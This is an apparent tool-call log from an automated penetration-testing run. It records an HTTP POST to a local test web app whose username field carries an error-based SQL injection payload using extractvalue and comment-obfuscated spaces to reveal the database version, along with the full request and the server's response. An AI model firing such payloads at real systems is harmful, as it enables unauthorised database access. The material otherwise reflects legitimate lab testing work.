# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-3
- **Call ID**: 3EcMk6OacY0huERkNRemWAhUMrI

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: username='/**/OR/**/extractvalue(1,concat(0x7e,version()))--/**/
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8080/search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/search.php)
[info] request packet (356 bytes):
POST /search.php HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 106
Content-Type: application/x-www-form-urlencoded

username=%27%2F%2A%2A%2FOR%2F%2A%2A%2Fextractvalue%281%2Cconcat%280x7e%2Cversion%28%29%29%29--%2F%2A%2A%2F
[info] remote 127.0.0.1:8080 is open
[info] dns: 266ns, connect: 260.777µs, server: 3.284461ms, total: 3.894149ms
[info] response: HTTP/1.1 200 OK (body size: 372)
[info] request packet [size:356] saved to /home/djx/yakit-projects/temp/http-request-2520877386.txt
[info] response packet [size:570] saved to /home/djx/yakit-projects/temp/http-response-3723253161.txt
[info] response packet (570 bytes):
HTTP/1.1 200 OK
Date: Wed, 03 Jun 2026 07:59:04 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 372

You are connected successfully!<br/> No results
<!-- The search form --> 
<form action="search.php" method="POST">
<div class="form-group">
  <label for="user">Username:</label>
  <input type="text" class="form-control" id="username" name="username">
</div>
<button type="submit" class="btn btn-default">Validate</button>
</form>
<a href="/index.php">Back to index</a><br>
``````````

## STDERR

(empty)
